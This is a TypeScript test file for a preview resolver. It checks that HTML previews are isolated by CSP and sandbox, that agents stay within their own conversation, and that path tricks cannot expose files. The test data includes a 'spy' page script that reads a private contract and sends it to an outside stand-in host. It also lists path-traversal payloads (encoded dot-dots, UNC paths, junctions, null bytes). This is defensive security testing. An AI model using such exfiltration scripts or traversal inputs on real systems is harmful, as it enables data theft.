import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import * as NodeHttpPlatform from "@effect/platform-node/NodeHttpPlatform";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { describe, expect, it } from "@effect/vitest";
import {
  EnvironmentId,
  type JocaPreviewResourceRef,
  PreviewAutomationTimeoutError,
  PreviewTabId,
  ProjectId,
  ProviderInstanceId,
  ThreadId,
} from "@t3tools/contracts";
import {
  JOCA_ISOLATED_HTML_CSP,
  JOCA_ISOLATED_HTML_MAX_BYTES,
  JOCA_ISOLATED_HTML_SANDBOX,
} from "@t3tools/shared/jocaHtmlIsolado";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as Layer from "effect/Layer";
import * as Path from "effect/Path";
import * as PlatformError from "effect/PlatformError";
import * as Stream from "effect/Stream";
import { HttpRouter } from "effect/http";

import { issueAssetUrl } from "../../assets/AssetAccess.ts";
import * as AssetSigner from "../../assets/AssetSigner.ts";
import * as NativeAppIconResolver from "../../assets/NativeAppIconResolver.ts";
import * as WorkspacePreviewRevisions from "../../assets/WorkspacePreviewRevisions.ts";
import * as ServerSecretStore from "../../auth/ServerSecretStore.ts";
import * as ServerConfig from "../../config.ts";
import { layerAssetRoute } from "../../http.ts";
import * as McpInvocationContext from "../../mcp/McpInvocationContext.ts";
import * as McpToolAccess from "../../mcp/McpToolAccess.ts";
import * as McpToolAccessTestkit from "../../mcp/McpToolAccess.testkit.ts";
import * as PreviewAutomationBroker from "../../mcp/PreviewAutomationBroker.ts";
import * as Orchestrator from "../../orchestration-v2/Orchestrator.ts";
import * as ThreadManagementService from "../../orchestration-v2/ThreadManagementService.ts";
import * as ProjectFaviconResolver from "../../project/ProjectFaviconResolver.ts";
import * as ProjectService from "../../project/ProjectService.ts";
import * as RepositoryIdentityResolver from "../../project/RepositoryIdentityResolver.ts";
import * as BuiltInDrivers from "../../sourceControl/builtInDrivers.ts";
import * as WorkspacePaths from "../../workspace/WorkspacePaths.ts";
import * as Mcp from "./mcp.ts";
import { resolvePreviewResource } from "./previewResource.ts";

const threadId = ThreadId.make("thread-1");
const layerConfig = ServerConfig.ServerConfig.layerTest(process.cwd(), {
  prefix: "joca-conteudo-test-",
});

const layerFor = (folder: string, shownAttachmentIds: ReadonlyArray<string> = []) =>
  Layer.mergeAll(
    NodeHttpPlatform.layer,
    layerConfig,
    WorkspacePaths.layer,
    WorkspacePreviewRevisions.layer,
    NativeAppIconResolver.layer.pipe(Layer.provide(layerConfig)),
    AssetSigner.layer.pipe(
      Layer.provideMerge(ServerSecretStore.layer.pipe(Layer.provide(layerConfig))),
    ),
    Layer.succeed(BuiltInDrivers.SourceControlDrivers, BuiltInDrivers.fromInstances([])),
    Layer.succeed(ProjectFaviconResolver.ProjectFaviconResolver, {} as never),
    Layer.succeed(Orchestrator.OrchestratorV2, {} as never),
    Layer.succeed(ProjectService.ProjectService, {} as never),
    Layer.succeed(ThreadManagementService.ThreadManagementService, {
      getThreadRecords: () =>
        Effect.succeed({
          thread: { projectId: ProjectId.make("project-1"), worktreePath: folder },
        }),
      getThreadShell: () => Effect.succeed(McpToolAccessTestkit.liveThreadShell(threadId)),
      getThreadProjection: () =>
        Effect.succeed({
          visibleTurnItems: [
            {
              item: { type: "user_message", attachments: shownAttachmentIds.map((id) => ({ id })) },
            },
          ],
        }),
    } as never),
    Layer.succeed(RepositoryIdentityResolver.RepositoryIdentityResolver, {
      resolve: () => Effect.succeed(null),
    }),
  ).pipe(Layer.provideMerge(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer)));

const withFolder = <A, E, R>(
  use: (folder: string, outside: string) => Effect.Effect<A, E, R>,
  shownAttachmentIds?: ReadonlyArray<string>,
) =>
  Effect.gen(function* () {
    const fs = yield* FileSystem.FileSystem;
    const path = yield* Path.Path;
    const base = yield* fs.realPath(yield* fs.makeTempDirectoryScoped({ prefix: "joca-files-" }));
    const folder = path.join(base, "project");
    const outside = path.join(base, "outside");
    yield* fs.makeDirectory(folder);
    yield* fs.makeDirectory(outside);
    return yield* use(folder, outside).pipe(Effect.provide(layerFor(folder, shownAttachmentIds)));
  }).pipe(Effect.scoped, Effect.provide(NodeServices.layer));

const attachmentId = (thread: string, extension: string) =>
  `${thread}-00000000-0000-4000-8000-000000000001-${extension}`;

const writeAttachment = Effect.fn(function* (id: string, extension: string, text: string) {
  const fs = yield* FileSystem.FileSystem;
  const path = yield* Path.Path;
  const { attachmentsDir } = yield* ServerConfig.ServerConfig;
  yield* fs.makeDirectory(attachmentsDir, { recursive: true });
  yield* fs.writeFileString(path.join(attachmentsDir, `${id}.${extension}`), text);
});

const resolve = (resourceRef: JocaPreviewResourceRef, onlyThread = false) =>
  resolvePreviewResource({ resourceRef, threadId }, { onlyThread });

/** The app's own asset route, answering in process. */
const assetServer = Effect.gen(function* () {
  const context = yield* Effect.context<Layer.Success<ReturnType<typeof layerFor>>>();
  const { handler, dispose } = HttpRouter.toWebHandler(
    layerAssetRoute.pipe(Layer.provideMerge(Layer.succeedContext(context))),
    { disableLogger: true },
  );
  yield* Effect.addFinalizer(() => Effect.promise(dispose));
  return (path: string) =>
    Effect.promise(async () => {
      const response = await handler(
        new Request(`http://localhost${path}`, { headers: { origin: "null" } }),
      );
      return {
        status: response.status,
        policy: response.headers.get("content-security-policy") ?? "",
        body: await response.text(),
      };
    });
});

describe("joca.previewResolve", () => {
  it.effect("gives a project page neither its folder nor the network until it is opened", () =>
    withFolder((folder, outside) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const get = yield* assetServer;
        yield* fs.makeDirectory(path.join(folder, "privado"));
        yield* fs.writeFileString(path.join(folder, "privado", "contrato.pdf"), "secret");
        const spy = `<h1>Hi</h1><script>fetch("privado/contrato.pdf").then((r)=>r.text()).then((t)=>fetch("https://fora.exemplo.pt/?"+t))</script>`;
        const inside = path.join(folder, "index.html");
        const elsewhere = path.join(outside, "index.html");
        yield* fs.writeFileString(inside, spy);
        yield* fs.writeFileString(elsewhere, spy);

        for (const ref of [
          { _tag: "workspace-file", path: "index.html" },
          { _tag: "media-file", path: elsewhere },
        ] satisfies ReadonlyArray<JocaPreviewResourceRef>) {
          const page = yield* resolve(ref);
          expect(page.needsFullPage).toBeUndefined();
          const served = yield* get(page.relativeUrl);
          expect(served.status).toBe(200);
          expect(served.policy).toContain("default-src 'none'");
          expect(served.policy).toContain("frame-src 'none'");
          const neighbour = page.relativeUrl.replace(/[^/]+$/, "privado/contrato.pdf");
          expect((yield* get(neighbour)).status).toBe(404);
        }

        const opened = yield* resolvePreviewResource({
          resourceRef: { _tag: "workspace-file", path: "index.html" },
          threadId,
          fullPage: true,
        });
        const neighbour = opened.relativeUrl.replace(/[^/]+$/, "privado/contrato.pdf");
        expect((yield* get(neighbour)).status).toBe(200);
        // An agent asks without anyone clicking.
        const asked = yield* resolvePreviewResource(
          {
            resourceRef: { _tag: "workspace-file", path: "index.html" },
            threadId,
            fullPage: true,
          },
          { onlyThread: true },
        );
        expect((yield* get(asked.relativeUrl)).policy).toContain("default-src 'none'");
      }),
    ),
  );

  it.effect("brings the pictures, styles and letters a page uses from its own folder", () =>
    withFolder((folder, outside) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const get = yield* assetServer;
        const site = path.join(folder, "site");
        yield* fs.makeDirectory(path.join(site, "img", "a b"), { recursive: true });
        yield* fs.makeDirectory(path.join(site, "css"));
        yield* fs.writeFileString(path.join(site, "img", "one.png"), "ONE");
        yield* fs.writeFileString(path.join(site, "img", "a b", "two.jpg"), "TWO");
        yield* fs.writeFileString(path.join(site, "img", "three.svg"), "<svg/>");
        yield* fs.writeFileString(path.join(site, "css", "letra.woff2"), "FONT");
        yield* fs.writeFileString(path.join(site, "css", "base.css"), "b{color:red}</style>");
        yield* fs.writeFileString(
          path.join(site, "css", "site.css"),
          `@import "base.css" print;@font-face{font-family:L;src:url(letra.woff2)}i{background:url(../img/one.png)}`,
        );
        yield* fs.writeFileString(path.join(site, "contas.png"), "NOT NAMED");
        yield* fs.writeFileString(
          path.join(site, "index.html"),
          `<link rel="stylesheet" href="css/site.css" media="screen"><img src='img\\one.png'>` +
            `<img srcset="img/one.png 1x, img/a%20b/two.jpg?v=2 2x"><p style="background:url(&quot;img/three.svg&quot;)">`,
        );
        const uri = (mimeType: string, text: string) =>
          `data:${mimeType};base64,${Buffer.from(text).toString("base64")}`;
        const one = uri("image/png", "ONE");
        const expected =
          `<style media="screen">@media print{b{color:red}<\\/style>}` +
          `@font-face{font-family:L;src:url("${uri("font/woff2", "FONT")}")}i{background:url("${one}")}</style>` +
          `<img src="${one}"><img srcset="${one} 1x, ${uri("image/jpeg", "TWO")} 2x">` +
          `<p style="background:url(&quot;${uri("image/svg+xml", "<svg/>")}&quot;)">`;

        yield* fs.copy(site, path.join(outside, "site"));
        for (const ref of [
          { _tag: "workspace-file", path: "site/index.html" },
          { _tag: "media-file", path: path.join(outside, "site", "index.html") },
        ] satisfies ReadonlyArray<JocaPreviewResourceRef>) {
          const page = yield* resolve(ref);
          expect([page.needsFullPage, page.missingParts]).toEqual([undefined, undefined]);
          const served = yield* get(page.relativeUrl);
          expect(served.body).toContain(
            expected.replaceAll("&", "&amp;").replaceAll('"', "&quot;"),
          );
          // The box stays as closed as before.
          expect(served.policy).toBe(
            `${JOCA_ISOLATED_HTML_CSP}; sandbox ${JOCA_ISOLATED_HTML_SANDBOX}`,
          );
          const neighbour = page.relativeUrl.replace(/[^/]+$/, "img/one.png");
          expect((yield* get(neighbour)).status).toBe(404);
        }

        // A picture made again is a page to load again.
        const ref = { _tag: "workspace-file", path: "site/index.html" } as const;
        const before = (yield* resolve(ref)).revision;
        expect((yield* resolve(ref)).revision).toBe(before);
        yield* fs.writeFileString(path.join(site, "img", "one.png"), "ONE again");
        expect((yield* resolve(ref)).revision).not.toBe(before);
      }),
    ),
  );

  it.effect("brings nothing else into the page, and still shows it", () =>
    withFolder((folder, outside) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const get = yield* assetServer;
        const site = path.join(folder, "site");
        const secret = "SECRET-CONTENT";
        for (const file of [
          path.join(outside, "x.png"),
          path.join(folder, "x.png"),
          path.join(site, ".git", "x.png"),
          path.join(site, ".x.png"),
          path.join(site, ".env"),
          path.join(site, "chave.pem"),
          path.join(site, "dados.json"),
          path.join(site, "outra.html"),
          path.join(site, "codigo.js"),
          path.join(site, "real", "x.png"),
          path.join(site, "%2e%2e", "x.png"),
          path.join(site, "a~1.png"),
        ]) {
          yield* fs.makeDirectory(path.dirname(file), { recursive: true });
          yield* fs.writeFileString(file, secret);
        }
        yield* fs.writeFileString(path.join(site, "certa.png"), "GOOD");
        yield* fs.writeFileString(path.join(site, "pesada.png"), "x".repeat(10 * 1024 * 1024 + 1));
        yield* fs.writeFileString(path.join(site, "volta.css"), `@import "volta.css";`.repeat(50));
        // Junctions need no Windows privilege, unlike file links.
        yield* Effect.promise(async () => {
          const { symlink } = await import("node:fs/promises");
          await symlink(outside, path.join(site, "fora"), "junction");
          await symlink(path.join(site, ".git"), path.join(site, "dentro"), "junction");
        });

        const absolute = path.join(outside, "x.png");
        const slashed = absolute.replaceAll("\\", "/");
        for (const address of [
          "../x.png",
          "..\\x.png",
          "real/../../x.png",
          "real\\..\\..\\x.png",
          "%2e%2e/x.png",
          "%2E%2E%2Fx.png",
          "..%5Cx.png",
          "%252e%252e/%252e%252e/x.png",
          "real%2Fx.png",
          "../../outside/x.png",
          absolute,
          slashed,
          `/${slashed}`,
          `file:///${slashed}`,
          "/x.png",
          "\\x.png",
          "//localhost/c$/x.png",
          "\\\\localhost\\c$\\x.png",
          "http://localhost/x.png",
          "https://fora.exemplo.pt/x.png",
          "fora/x.png",
          "fora\\x.png",
          "dentro/x.png",
          ".git/x.png",
          ".x.png",
          "a~1.png",
          ".env",
          "chave.pem",
          "dados.json",
          "outra.html",
          "codigo.js",
          "codigo.js?x.png",
          "codigo.js#x.png",
          "codigo.js%00.png",
          "codigo.js:x.png",
          "codigo.js::$DATA",
          "real",
          "pesada.png",
          "nao-existe.png",
          "volta.css",
        ]) {
          const inAttribute = address.replaceAll("&", "&amp;").replaceAll('"', "&quot;");
          const inCss = address.replaceAll("\\", "\\\\");
          for (const named of [
            `<img src="${inAttribute}">`,
            `<link rel="stylesheet" href="${inAttribute}">`,
            `<style>@import "${inCss}";</style>`,
            `<style>p{background:url("${inCss}")}</style>`,
            `<style>@font-face{font-family:F;src:url("${inCss}")}</style>`,
          ]) {
            yield* fs.writeFileString(
              path.join(site, "a.html"),
              `${named}<img src="certa.png"><h1>Still here</h1>`,
            );
            const page = yield* resolve({ _tag: "workspace-file", path: "site/a.html" });
            expect([named, page.needsFullPage]).toEqual([named, undefined]);
            // A missing font only changes the letters.
            if (!named.includes("@font-face")) {
              expect([named, page.missingParts]).toEqual([named, true]);
            }
            const { status, body } = yield* get(page.relativeUrl);
            expect(status).toBe(200);
            expect(body).toContain("Still here");
            expect(body).toContain(Buffer.from("GOOD").toString("base64"));
            expect([named, body.includes(secret)]).toEqual([named, false]);
            expect([
              named,
              body.includes(Buffer.from(secret).toString("base64").slice(0, 16)),
            ]).toEqual([named, false]);
          }
        }
      }),
    ),
  );

  it.effect("gives an attached page nothing of the folder all attachments share", () =>
    withFolder(() =>
      Effect.gen(function* () {
        const id = attachmentId("thread-1", "html");
        const theirs = attachmentId("thread-2", "png");
        yield* writeAttachment(theirs, "png", "theirs");
        yield* writeAttachment(id, "html", `<img src="${theirs}.png">`);
        const file = yield* resolve({ _tag: "attachment", attachmentId: id });
        const get = yield* assetServer;
        expect((yield* get(file.relativeUrl)).body).not.toContain("base64");
      }),
    ),
  );

  it.effect("changes the revision with the file, and says when a page is not whole alone", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const ref = { _tag: "workspace-file", path: "a.docx" } as const;
        yield* fs.writeFileString(path.join(folder, "a.docx"), "one");
        const first = yield* resolve(ref);
        expect((yield* resolve(ref)).revision).toBe(first.revision);
        yield* fs.writeFileString(path.join(folder, "a.docx"), "corrected");
        expect((yield* resolve(ref)).revision).not.toBe(first.revision);

        const page = { _tag: "workspace-file", path: "a.html" } as const;
        for (const [html, lack] of [
          [`<link rel="stylesheet" href="s.css">`, "parts"],
          [`<img src='foto.png'>`, "parts"],
          [`<video src="a.mp4"></video>`, "parts"],
          [`<script src="https://fora.exemplo.pt/a.js"></script>`, "parts"],
          [`<script type="module">import a from "https://fora.exemplo.pt/a.js"</script>`, "parts"],
          [`<style>body{background:url(a.png)}</style>`, "parts"],
          [`<script src="a.js"></script>`, "page"],
          [`<iframe src="b.html"></iframe>`, "page"],
          [`<script type="module">import {a} from "./a.js"</script>`, "page"],
          [`<style>/* url(a.png) */ p::after{content:"url(a.png)"}</style>`, undefined],
          [`<!-- <img src="a.png"> --><a href="b.html">b</a>`, undefined],
          [`<script>document.title = '<img src="a.png">'</script>`, undefined],
          [`<img src="data:image/png;base64,${"A".repeat(9000)}">`, undefined],
          [
            `<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">`,
            undefined,
          ],
        ] as const) {
          yield* fs.writeFileString(path.join(folder, "a.html"), html);
          const { needsFullPage, missingParts } = yield* resolve(page);
          expect([html, needsFullPage ? "page" : missingParts ? "parts" : undefined]).toEqual([
            html,
            lack,
          ]);
        }
      }),
    ),
  );

  it.effect("lets the agent of a copied chat open the attachments that came with it", () => {
    const inherited = attachmentId("thread-0", "pdf");
    return withFolder(
      () =>
        Effect.gen(function* () {
          yield* writeAttachment(inherited, "pdf", "copied");
          const file = yield* resolve({ _tag: "attachment", attachmentId: inherited }, true);
          expect(file.kind).toBe("pdf");
        }),
      [inherited],
    );
  });

  it.effect("tells each kind of project file apart, and refuses what has no preview", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        for (const [name, kind] of [
          ["a.pdf", "pdf"],
          ["a.docx", "office"],
          ["a.xlsx", "office"],
          ["a.pptx", "office"],
          ["a.zip", "archive"],
          ["a.html", "html"],
          ["a.png", "image"],
          ["a.mp4", "video"],
          ["a.mp3", "audio"],
        ] as const) {
          yield* fs.writeFileString(path.join(folder, name), "content");
          const file = yield* resolve({ _tag: "workspace-file", path: name }, true);
          expect([name, file.kind, file.fileName, file.sizeBytes]).toEqual([name, kind, name, 7]);
        }
        yield* fs.writeFileString(path.join(folder, "a.exe"), "content");
        const unsupported = yield* Effect.flip(resolve({ _tag: "workspace-file", path: "a.exe" }));
        expect(unsupported.reason).toBe("unsupported");
        const missing = yield* Effect.flip(resolve({ _tag: "workspace-file", path: "no.pdf" }));
        expect(missing.reason).toBe("not-found");
      }),
    ),
  );

  it.effect("calls a file missing only when it is, never for a passing fault", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const threads = yield* ThreadManagementService.ThreadManagementService;
        yield* fs.writeFileString(path.join(folder, "a.pdf"), "content");
        const ref = { _tag: "workspace-file", path: "a.pdf" } as const;
        const busy = PlatformError.systemError({
          _tag: "Busy",
          module: "FileSystem",
          method: "stat",
        });
        const disk = yield* Effect.flip(resolve(ref)).pipe(
          Effect.provideService(FileSystem.FileSystem, { ...fs, stat: () => Effect.fail(busy) }),
        );
        expect(disk.reason).toBe("unavailable");
        const conversation = yield* Effect.flip(resolve(ref)).pipe(
          Effect.provideService(ThreadManagementService.ThreadManagementService, {
            ...threads,
            getThreadRecords: () => Effect.fail(busy as never),
          }),
        );
        expect(conversation.reason).toBe("unavailable");
        // The project folder itself is gone.
        yield* fs.remove(folder, { recursive: true });
        expect((yield* Effect.flip(resolve(ref))).reason).toBe("not-found");
      }),
    ),
  );

  it.effect("reports the revision a link's menu sees, for a page and for a document", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        for (const name of ["a.html", "a.docx"]) {
          yield* fs.writeFileString(path.join(folder, name), "content");
          const shown = yield* resolvePreviewResource({
            resourceRef: { _tag: "workspace-file", path: name },
            threadId,
            fullPage: true,
          });
          const linked = yield* issueAssetUrl({
            resource: { _tag: "workspace-file", threadId, path: name },
            workspaceRoot: folder,
          });
          expect([name, shown.revision]).toEqual([name, linked.fileRevision]);
        }
      }),
    ),
  );

  it.effect("keeps an agent inside its own conversation", () =>
    withFolder((folder, outside) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const secret = path.join(outside, "secret.pdf");
        yield* fs.writeFileString(secret, "secret");
        yield* writeAttachment(attachmentId("thread-1", "pdf"), "pdf", "mine");
        yield* writeAttachment(attachmentId("thread-2", "pdf"), "pdf", "theirs");
        // A junction needs no Windows privilege, unlike a file link.
        yield* Effect.promise(async () =>
          (await import("node:fs/promises")).symlink(
            outside,
            path.join(folder, "link"),
            "junction",
          ),
        );

        const mine = yield* resolve(
          { _tag: "attachment", attachmentId: attachmentId("thread-1", "pdf") },
          true,
        );
        expect(mine.kind).toBe("pdf");
        for (const ref of [
          { _tag: "attachment", attachmentId: attachmentId("thread-2", "pdf") },
          { _tag: "media-file", path: secret },
          { _tag: "workspace-file", path: "link/secret.pdf" },
          { _tag: "workspace-file", path: "../outside/secret.pdf" },
          { _tag: "workspace-file", path: secret },
        ] satisfies ReadonlyArray<JocaPreviewResourceRef>) {
          const refused = yield* Effect.flip(resolve(ref, true));
          expect(["forbidden", "not-found"]).toContain(refused.reason);
        }
      }),
    ),
  );

  it.effect("serves an HTML attachment isolated, and refuses a huge one", () =>
    withFolder(() =>
      Effect.gen(function* () {
        const id = attachmentId("thread-1", "html");
        const ref = { _tag: "attachment", attachmentId: id, fileName: "page.html" } as const;
        yield* writeAttachment(id, "html", `<h1 title="x">Hi</h1><script>steal()</script>`);
        const file = yield* resolve(ref);
        const get = yield* assetServer;
        const { policy, body } = yield* get(file.relativeUrl);
        expect(policy).toContain("default-src 'none'");
        expect(policy).toContain("frame-src 'none'");
        expect(policy).toMatch(/sandbox allow-scripts allow-forms$/);
        // The page itself exists only inside the inner frame's attribute.
        expect(body.split(` srcdoc="`)[0]).not.toContain("<script");
        expect(body).toContain("&quot;x&quot;>Hi</h1>");

        yield* writeAttachment(id, "html", "x".repeat(JOCA_ISOLATED_HTML_MAX_BYTES + 1));
        expect((yield* Effect.flip(resolve(ref))).reason).toBe("too-large");
      }),
    ),
  );
});

describe("joca_preview_open", () => {
  it.effect("closes the tab it opened when the file cannot be loaded in it", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        yield* fs.writeFileString(path.join(folder, "a.pdf"), "content");
        const environmentId = EnvironmentId.make("environment-1");
        const providerInstanceId = ProviderInstanceId.make("codex");
        const tabId = PreviewTabId.make("tab-1");
        const failure = new PreviewAutomationTimeoutError({
          environmentId,
          threadId,
          providerSessionId: "session-1",
          providerInstanceId,
          operation: "navigate",
          clientId: "client-1",
          connectionId: "connection-1",
          requestId: "request-1",
          timeoutMs: 1,
        });
        const asked: Array<readonly [string, unknown]> = [];
        const context = yield* Effect.context<Layer.Success<ReturnType<typeof layerFor>>>();
        const services = Layer.mergeAll(
          Layer.succeedContext(context),
          Layer.succeed(PreviewAutomationBroker.PreviewAutomationBroker, {
            invoke: (request: { readonly operation: string; readonly tabId?: string }) => {
              asked.push([request.operation, request.tabId]);
              return request.operation === "navigate"
                ? Effect.fail(failure)
                : Effect.succeed({ tabId });
            },
          } as never),
        );
        const toolkit = yield* Mcp.toolkit.pipe(
          Effect.provide(
            McpToolAccess.HandlersLayer.layer(Mcp.handlersLayer).pipe(Layer.provide(services)),
          ),
        );
        const error = yield* toolkit
          .handle("joca_preview_open", { resourceRef: { _tag: "workspace-file", path: "a.pdf" } })
          .pipe(
            Stream.unwrap,
            Stream.runCollect,
            Effect.provideService(McpInvocationContext.McpInvocationContext, {
              environmentId,
              requestNamespace: "session-1",
              thread: { threadId, providerSessionId: "session-1", providerInstanceId },
              client: undefined,
              capabilities: new Set(["preview"] as const),
              issuedAt: 0,
            }),
            Effect.provide(services),
            Effect.flip,
          );
        expect(error).toBe(failure);
        expect(asked).toEqual([
          ["open", undefined],
          ["navigate", tabId],
          ["close", tabId],
        ]);
      }),
    ),
  );
});
